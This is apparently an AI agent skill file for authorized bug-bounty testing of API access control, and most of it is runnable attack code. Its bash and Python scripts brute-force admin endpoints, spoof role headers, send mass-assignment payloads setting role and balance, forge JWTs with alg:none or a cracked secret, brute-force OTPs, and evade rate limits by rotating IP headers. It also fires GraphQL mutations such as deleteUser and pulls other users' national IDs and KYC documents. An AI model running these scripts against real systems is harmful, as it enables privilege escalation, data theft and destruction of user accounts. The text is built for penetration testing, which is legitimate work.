---
name: api-abuse
description: "Invoke this skill when the task is finding unauthorized access and API abuse vulnerabilities on an authorized target: broken function-level authorization (regular user accessing admin-only endpoints), horizontal privilege escalation (accessing other users' data), vertical privilege escalation (gaining admin/staff roles), mass assignment to overwrite restricted fields like role/admin/balance, JWT role claim manipulation, API endpoint enumeration for undocumented admin paths, rate limit abuse for sensitive operations, and GraphQL/REST API access control gaps. Bug bounty and authorized engagement use only."
---

# Unauthorized Access and API Abuse

Under an **authorized** engagement, test whether the application enforces access controls correctly at the API layer. Applications commonly implement authorization in the UI but not in the API, allowing a regular user to call admin-only endpoints directly. Mass assignment vulnerabilities allow overwriting protected fields like `role`, `is_admin`, or `balance` by sending extra parameters the UI doesn't expose. All testing uses your own test accounts. Prove with one confirming response — do not access real users' data beyond what is needed to confirm the vulnerability.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Testing admin API endpoints with a regular user session | Exploiting admin access to view or modify real users' data |
| Sending extra body fields (mass assignment) with your own account | Using mass assignment to elevate privileges on real production users |
| Testing horizontal access with two accounts you control | Accessing real users' data beyond one confirming record |
| Rate limit testing with controlled request sequences | Sending high-volume traffic that impacts service availability |

## Phase 1: Discover hidden admin and internal endpoints

```bash
TARGET="https://target.example.com"
SESSION_USER="<regular-user-session>"

# Brute force admin/staff/internal endpoint paths
ADMIN_PATHS=(
    "/admin" "/admin/" "/api/admin" "/api/admin/"
    "/admin/users" "/admin/dashboard" "/admin/stats"
    "/api/admin/users" "/api/admin/accounts"
    "/api/staff" "/api/internal" "/api/management"
    "/api/backoffice" "/api/support"
    "/api/v1/admin" "/api/v2/admin"
    "/superadmin" "/moderator"
    "/api/users/all" "/api/users/list"
    "/api/accounts/all" "/api/customers/list"
    "/api/export/users" "/api/reports/users"
    "/api/analytics/users" "/api/bulk"
    "/api/admin/kyc" "/api/admin/transactions"
    "/api/admin/logs" "/api/admin/audit"
    "/api/settings/global" "/api/config"
)

echo "Testing admin paths with regular user session:"
for path in "${ADMIN_PATHS[@]}"; do
    status=$(curl -s -o /dev/null -w "%{http_code}" "${TARGET}${path}" \
        -H "Cookie: session=${SESSION_USER}" --max-time 5)
    # 200/201/301/302 all worth noting; 403 means exists but blocked
    case "$status" in
        200|201) echo "ACCESSIBLE (${status}): ${path}" ;;
        403)     echo "EXISTS but 403 (${status}): ${path} — try with elevated headers" ;;
        301|302) echo "REDIRECT (${status}): ${path}" ;;
    esac
done
```

## Phase 2: Broken Function Level Authorization (BFLA)

```bash
TARGET="https://target.example.com"
SESSION_ADMIN="<admin-session>"
SESSION_USER="<regular-user-session>"

# Step 1: Map admin API calls by logging admin session in browser/proxy
# Record endpoints like: GET /api/admin/users, DELETE /api/admin/user/{id}

# Step 2: Replay those requests with regular user session
ADMIN_ENDPOINTS=(
    "GET /api/admin/users"
    "GET /api/admin/transactions"
    "GET /api/admin/kyc-queue"
    "GET /api/users?role=admin"
    "GET /api/admin/export/users"
    "POST /api/admin/user/ban"
    "DELETE /api/admin/user/<user-id>"
    "PUT /api/admin/settings"
)

for endpoint in "${ADMIN_ENDPOINTS[@]}"; do
    method=$(echo "$endpoint" | cut -d' ' -f1)
    path=$(echo "$endpoint" | cut -d' ' -f2)
    
    admin_code=$(curl -s -o /dev/null -w "%{http_code}" -X "$method" "${TARGET}${path}" \
        -H "Cookie: session=${SESSION_ADMIN}")
    user_code=$(curl -s -o /dev/null -w "%{http_code}" -X "$method" "${TARGET}${path}" \
        -H "Cookie: session=${SESSION_USER}")
    
    # If both return same 2xx → BFLA!
    if [[ "$admin_code" == 2* ]] && [[ "$user_code" == 2* ]]; then
        echo "BFLA: ${method} ${path} — admin:${admin_code} user:${user_code}"
    fi
done

# Step 3: Try adding admin-bypass headers with user session
for path in /api/admin/users /api/admin/stats /api/users/all; do
    for header in \
        "X-Role: admin" \
        "X-Admin: true" \
        "X-Is-Admin: 1" \
        "X-User-Role: admin" \
        "X-Override-Role: admin" \
        "X-Forwarded-User: admin" \
        "X-Original-URL: /api/admin/users" \
        "X-Rewrite-URL: /api/admin/users"; do
        
        status=$(curl -s -o /dev/null -w "%{http_code}" "${TARGET}${path}" \
            -H "Cookie: session=${SESSION_USER}" \
            -H "$header")
        [ "$status" = "200" ] && echo "HEADER BYPASS with '${header}' on ${path}"
    done
done
```

## Phase 3: Mass assignment — overwrite role/admin/balance

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Step 1: Note what your profile currently shows (role, is_admin, balance, etc.)
BEFORE=$(curl -s "${TARGET}/api/user/me" -H "Cookie: session=${SESSION}")
echo "Before mass assignment:"
echo "$BEFORE" | jq '{role, is_admin, balance, permissions, tier, credit}'

# Step 2: Try sending extra privileged fields in a normal update request
MASS_ASSIGNMENT_PAYLOADS=(
    '{"name": "Test", "role": "admin"}'
    '{"name": "Test", "is_admin": true}'
    '{"name": "Test", "admin": true}'
    '{"name": "Test", "role": "staff"}'
    '{"name": "Test", "permissions": ["admin", "read_all", "write_all"]}'
    '{"name": "Test", "account_type": "premium"}'
    '{"name": "Test", "tier": "enterprise"}'
    '{"name": "Test", "credit": 999999}'
    '{"name": "Test", "balance": 999999}'
    '{"name": "Test", "verified": true}'
    '{"name": "Test", "kyc_status": "approved"}'
    '{"name": "Test", "subscription": "premium"}'
)

for payload in "${MASS_ASSIGNMENT_PAYLOADS[@]}"; do
    curl -s -X PUT "${TARGET}/api/user/profile" \
        -H "Cookie: session=${SESSION}" \
        -H "Content-Type: application/json" \
        -d "$payload" > /dev/null
    
    # Check if the field was accepted
    AFTER=$(curl -s "${TARGET}/api/user/me" -H "Cookie: session=${SESSION}")
    
    # Compare role/is_admin fields
    field_changed=$(python3 -c "
import json, sys
before = json.loads('${BEFORE}')
after = json.loads('$AFTER')
for f in ['role','is_admin','admin','permissions','tier','balance','credit','verified']:
    if str(before.get(f,'')) != str(after.get(f,'')):
        print(f'CHANGED: {f} = {after.get(f)}')
" 2>/dev/null)
    [ -n "$field_changed" ] && echo "MASS ASSIGNMENT with ${payload}: ${field_changed}"
done
```

## Phase 4: Horizontal privilege escalation (accessing other users' resources)

```bash
TARGET="https://target.example.com"
SESSION_A="<account-A-session>"
B_ID="<account-B-id>"

# Test all resource endpoints that use a resource ID
# Replace A's resource IDs with B's IDs in every request

RESOURCE_ENDPOINTS=(
    "/api/user/${B_ID}"
    "/api/user/${B_ID}/profile"
    "/api/user/${B_ID}/orders"
    "/api/user/${B_ID}/transactions"
    "/api/user/${B_ID}/addresses"
    "/api/user/${B_ID}/payment-methods"
    "/api/user/${B_ID}/kyc"
    "/api/user/${B_ID}/documents"
    "/api/user/${B_ID}/notifications"
    "/api/account/${B_ID}"
    "/api/invoice/${B_ID}"
)

for endpoint in "${RESOURCE_ENDPOINTS[@]}"; do
    response=$(curl -s "${TARGET}${endpoint}" -H "Cookie: session=${SESSION_A}")
    code=$(curl -s -o /dev/null -w "%{http_code}" "${TARGET}${endpoint}" -H "Cookie: session=${SESSION_A}")
    
    if [ "$code" = "200" ]; then
        pii=$(echo "$response" | python3 -c "
import sys, json, re
data = sys.stdin.read()
try:
    d = json.loads(data)
    pii_found = []
    def check(obj, path=''):
        if isinstance(obj, dict):
            for k,v in obj.items():
                p = f'{path}.{k}' if path else k
                if any(x in k.lower() for x in ['phone','email','mobile','id_card','national','passport','address','name','dob']):
                    if v: pii_found.append(f'{p}={str(v)[:4]}***')
                check(v, p)
        elif isinstance(obj, list):
            for i,item in enumerate(obj[:2]): check(item, f'{path}[{i}]')
    check(d)
    print('PII:', pii_found[:5])
except: pass
" 2>/dev/null)
        echo "ACCESSIBLE: ${endpoint} (${code}) ${pii}"
    fi
done
```

## Phase 5: Vertical privilege escalation via JWT manipulation

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Get current JWT from Authorization header or cookie
JWT=$(curl -s "${TARGET}/api/user/me" -H "Cookie: session=${SESSION}" -v 2>&1 \
    | grep -oP '(?<=Authorization: Bearer )[^\s]+')
# Or from cookie
JWT=$(echo "$SESSION" | grep -oP 'jwt=[^;]+' | cut -d= -f2)

echo "Current JWT: ${JWT:0:20}..."

# Decode and inspect claims
jwt_tool "$JWT" -d 2>/dev/null | head -30

# Try role escalation
# Option 1: alg:none bypass
jwt_tool "$JWT" -X a 2>/dev/null

# Option 2: Weak secret brute force
jwt_tool "$JWT" -C -d /usr/share/wordlists/rockyou.txt 2>/dev/null | grep "Secret"

# Option 3: Tamper mode — change role claim
jwt_tool "$JWT" -T 2>/dev/null
# When prompted: change role from "user" to "admin", is_admin from false to true

# Option 4: JWKS spoofing (if the app accepts jwks_uri from token header)
jwt_tool "$JWT" -X s 2>/dev/null

# Test the modified token against admin endpoints
MODIFIED_JWT="<modified-jwt-from-jwt_tool>"
curl -s "${TARGET}/api/admin/users" \
    -H "Authorization: Bearer ${MODIFIED_JWT}" | jq '.[] | {id,email,role}' | head -5
```

## Phase 6: Rate limit abuse — bypass per-user limits

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Test password reset OTP brute force (if no rate limit)
for i in $(seq 1 20); do
    resp=$(curl -s -X POST "${TARGET}/api/auth/verify-otp" \
        -H "Cookie: session=${SESSION}" \
        -H "Content-Type: application/json" \
        -d "{\"otp\": \"${i}${i}${i}${i}\", \"email\": \"test@example.com\"}" \
        -w "\n%{http_code}")
    code=$(echo "$resp" | tail -1)
    body=$(echo "$resp" | head -1)
    echo "Attempt $i: HTTP $code"
    [ "$code" = "429" ] && { echo "Rate limited at attempt $i"; break; }
    echo "$body" | grep -qi "success\|verified\|token" && { echo "OTP accepted at attempt $i!"; break; }
done

# Bypass rate limit with header rotation
IP_VARIATIONS=("127.0.0.1" "10.0.0.1" "172.16.0.1" "192.168.1.1" "1.1.1.1" "8.8.8.8")
for ip in "${IP_VARIATIONS[@]}"; do
    resp=$(curl -s -X POST "${TARGET}/api/auth/forgot-password" \
        -H "Content-Type: application/json" \
        -H "X-Forwarded-For: ${ip}" \
        -H "X-Real-IP: ${ip}" \
        -d '{"email": "victim@example.com"}' -w "\n%{http_code}")
    code=$(echo "$resp" | tail -1)
    echo "IP ${ip}: HTTP $code"
done
```

## Phase 7: GraphQL broken access control

```bash
TARGET="https://target.example.com/graphql"
SESSION_USER="<regular-user-session>"
B_ID="<account-B-id>"

# Try admin-only mutations with user session
ADMIN_MUTATIONS=(
    "mutation { deleteUser(id: \"${B_ID}\") { success } }"
    "mutation { banUser(id: \"${B_ID}\", reason: \"test\") { success } }"
    "mutation { updateUserRole(id: \"${B_ID}\", role: admin) { success } }"
    "mutation { approveKYC(userId: \"${B_ID}\") { success } }"
    "mutation { refundTransaction(transactionId: \"test\", amount: 1) { success } }"
)

for mutation in "${ADMIN_MUTATIONS[@]}"; do
    result=$(curl -s -X POST "$TARGET" \
        -H "Cookie: session=${SESSION_USER}" \
        -H "Content-Type: application/json" \
        -d "{\"query\": \"${mutation}\"}" | jq .)
    
    # Check if error says "unauthorized" or if it succeeded
    if ! echo "$result" | grep -qiE "unauthorized|forbidden|not authorized|permission denied"; then
        echo "POTENTIAL BFLA in GraphQL:"
        echo "$mutation" | head -c 80
        echo "$result" | head -c 100
    fi
done

# Try accessing other user's data via GraphQL
curl -s -X POST "$TARGET" \
    -H "Cookie: session=${SESSION_USER}" \
    -H "Content-Type: application/json" \
    -d "{\"query\": \"{ user(id: \\\"${B_ID}\\\") { email phone nationalId address { street city } kyc { documentUrl } } }\"}" | jq .
```

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| curl + jq | Endpoint probing, mass assignment testing, response comparison | Always available |
| jwt_tool | JWT role claim manipulation, alg:none, JWKS spoofing | Available in image |
| ffuf | Admin endpoint brute force | Available in image |
| nuclei | Access control misconfiguration templates | `nuclei -t vulnerabilities/generic/` |
| python3 | Response differential analysis, PII field detection | Always available |

## Completion self-check

- [ ] Admin/staff/internal endpoint paths were enumerated and tested with regular user session.
- [ ] All admin-only endpoints accessible to regular users are recorded as BFLA findings.
- [ ] Mass assignment was tested on all update/register endpoints with privileged field names.
- [ ] Horizontal escalation was tested across all resource endpoints with two test accounts.
- [ ] JWT claims were decoded; role manipulation was attempted.
- [ ] Rate limits on OTP/password-reset were tested; IP header bypass was tried.
- [ ] GraphQL mutations that should be admin-only were tested with regular user session.
- [ ] Evidence includes the request payload and response confirming unauthorized access.
